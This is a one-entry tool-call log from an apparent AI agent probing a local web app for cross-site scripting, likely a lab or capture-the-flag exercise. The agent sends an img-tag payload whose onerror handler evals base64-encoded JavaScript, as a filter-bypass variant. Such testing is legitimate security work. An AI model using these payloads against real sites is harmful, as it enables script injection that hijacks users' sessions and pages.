# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, fallback to do_http_request if batch fails","directly_call_identifier":"encoding_bypass_remaining_variants","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32826","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"XSS","max-body-size":4096,"method":"GET","paths":"/page","query-params":"name=\u003cimg src=x onerror=eval(atob('YWxlcnQoJ1hTUycp'))\u003e","redirect-times":3,"timeout":10},"next_movements":[{"id":"encoding_bypass_batch1","op":"done"}]}
```

